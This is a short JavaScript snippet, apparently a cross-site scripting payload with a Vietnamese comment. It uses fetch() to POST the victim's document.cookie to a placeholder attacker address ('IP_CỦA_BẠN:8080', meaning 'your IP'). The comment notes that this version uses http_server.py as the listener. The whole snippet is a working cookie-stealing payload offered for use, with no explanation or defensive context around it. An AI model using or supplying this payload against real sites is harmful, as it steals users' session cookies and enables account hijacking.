fetch('IP_CỦA_BẠN:8080', {
    method: 'POST',
    mode: 'no-cors',
    body: document.cookie
});

//Khác với bản trước, bản này dùng http_server.py làm listener
